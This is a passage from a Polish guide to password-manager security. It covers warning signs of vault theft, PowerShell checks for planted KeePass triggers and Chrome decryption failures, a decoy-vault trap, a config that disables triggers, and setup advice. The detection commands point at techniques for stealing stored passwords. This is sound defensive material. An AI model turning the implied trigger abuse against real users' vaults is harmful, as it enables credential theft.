| Nieudane odszyfrowanie w Chrome | Dziennik Aplikacji, źródło Chrome, zdarzenie 257 | Inny program próbuje czytać dane |
| Dostęp do archiwum online z nowego urządzenia | Dziennik usługi | Ukradzione hasło główne lub sesja |

```powershell
# Triggery pozostawione w konfiguracjach użytkowników
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Nieudane sprawdzenia ochrony Chrome
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

Pierwsze polecenie powinno zostać puste. Jeśli coś znajdzie, sprawdź, czy ten trigger stworzył użytkownik. Zdarzenie 257 może też powstać z profilu przeniesionego na inny komputer: to poszlaka, nie wyrok.

Prosta pułapka: umieść w udostępnionym folderze sfałszowany plik `.kdbx` o wiarygodnej nazwie i ustaw alarm na każdego, kto go otworzy. Nikt nie ma powodu go otwierać, więc każde otwarcie jest podejrzane.

## Jak chronić archiwum haseł

Dla ciebie, według ważności:

1. **Długie hasło główne, tylko do tego.** Sześć słów wylosowanych przez program, a nie znane powiedzenie.
2. **Weryfikacja dwuetapowa** na koncie menedżera i na e-mailu, który służy do odzyskiwania.
3. **Automatyczna blokada** po kilku minutach i przy zamknięciu laptopa.
4. **Aktualizacje** programu, rozszerzenia i przeglądarki.
5. **Bez fraz odzyskiwania** portfeli kryptowalut w archiwum.
6. **Kopia zapasowa** archiwum, zaszyfrowana, na odłączonym nośniku.

W firmie dochodzi KeePass 2.54 lub nowszy wszędzie, lista dozwolonych rozszerzeń w przeglądarce, użytkownicy bez uprawnień administratora i okresowe szukanie `.kdbx` w udziałach. Triggery można wyłączyć dla wszystkich przez [narzucony plik konfiguracyjny](https://keepass.info/help/kb/config_enf.html), `KeePass.config.enforced.xml`, w folderze programu:

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

Jeśli archiwum już wyciekło, sama zmiana hasła głównego **nie wystarczy**: kto ma starą kopię, atakuje ją starym hasłem. Trzeba zmienić hasła, które zawiera, zaczynając od e-maila, banku i administracji. Reszta pracy jest w przewodniku o wycieku danych.

## Jak zacząć używać menedżera haseł krok po kroku

Nie musisz przenosić wszystkiego pierwszego dnia: zacznij od kont, które się liczą.

1. **Wybierz jeden** z tabeli powyżej i pobierz go ze strony oficjalnej.
2. **Utwórz hasło główne** z sześciu losowych słów. Zapisz je na kartce i schowaj do bezpiecznej szuflady, aż będziesz je znać na pamięć.
3. **Przygotuj odzyskiwanie** i włącz weryfikację dwuetapową.
4. **Zainstaluj aplikację i rozszerzenie** na telefonie i komputerze i ustaw automatyczną blokadę.
5. **Zaimportuj hasła z przeglądarki.** Wyeksportowany plik (CSV) jest w jawnym tekście: zaimportuj go, potem usuń i opróżnij kosz.
6. **Zmień ważne hasła**: najpierw e-mail, potem bank, social media i sklepy z zapisaną kartą. Niech menedżer generuje je o długości 20 znaków.
7. **Wyłącz zapisywanie haseł w przeglądarce**, żeby nie zostały dwa różne archiwa.
8. **Uporządkuj pozostałe strony** w miarę wchodzenia na nie.

Z KeePassXC pierwsze kroki zrobisz też z terminala:

```bash
# Sześć losowych słów na hasło główne
keepassxc-cli diceware -W 6
# Tworzy archiwum i pyta o hasło
keepassxc-cli db-create -p Vault.kdbx
# Dodaje konto z wygenerowanym hasłem o długości 24 znaków
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# Pokazuje typ zabezpieczenia i liczbę słabych haseł
keepassxc-cli db-info Vault.kdbx
```

W naszym teście z wersją 2.7.6 `db-create` użył KDF opartej na AES z milionem obrotów. Jeśli chcesz Argon2, odporniejszego na karty graficzne, utwórz archiwum z interfejsu i sprawdź ustawienia szyfrowania.

## Często zadawane pytania o menedżery haseł

### Lepsza przeglądarka czy osobny program?

Przeglądarka wystarcza, jeśli ją aktualizujesz, blokujesz urządzenie i zawsze używasz tego samego ekosystemu. Osobny program lepiej sprawdza się przy różnych urządzeniach, hasłach do udostępnienia albo w pracy, gdzie użytkownik Windows jest celem, bo taki program ma własne hasło i własną blokadę.

### Czy można zapisać hasła w zeszycie?

Tak, to mniej absurdalne, niż się wydaje. Zeszytu nie ukradnie internet. Można go zgubić, spalić albo przeczyta go ktoś, kto wejdzie do domu, i nie ostrzeże, że strona jest fałszywa. To akceptowalne dla kogoś, kto nie używa programu, pod warunkiem że hasła są różne, a zeszyt leży zamknięty w domu, z dala od komputera. Nie pisz „hasło do banku”: użyj podpowiedzi zrozumiałej tylko dla ciebie.

### Czy kody weryfikacyjne powinny być w tym samym archiwum?

Wygodnie, i to nadal dużo lepiej niż ich nie mieć. Ale kto otworzy archiwum, ma hasło i kod razem. Przy e-mailu, banku i samym menedżerze trzymaj drugi składnik osobno: klucz fizyczny albo osobną aplikację.

## Źródła

- [NCSC: co sądzi o menedżerach haseł](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD: CVE-2023-32784, hasło główne KeePass w pamięci](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat: typy hashy, z testem HackITA na wymyślonych archiwach](https://hashcat.net/wiki/doku.php?id=example_hashes)
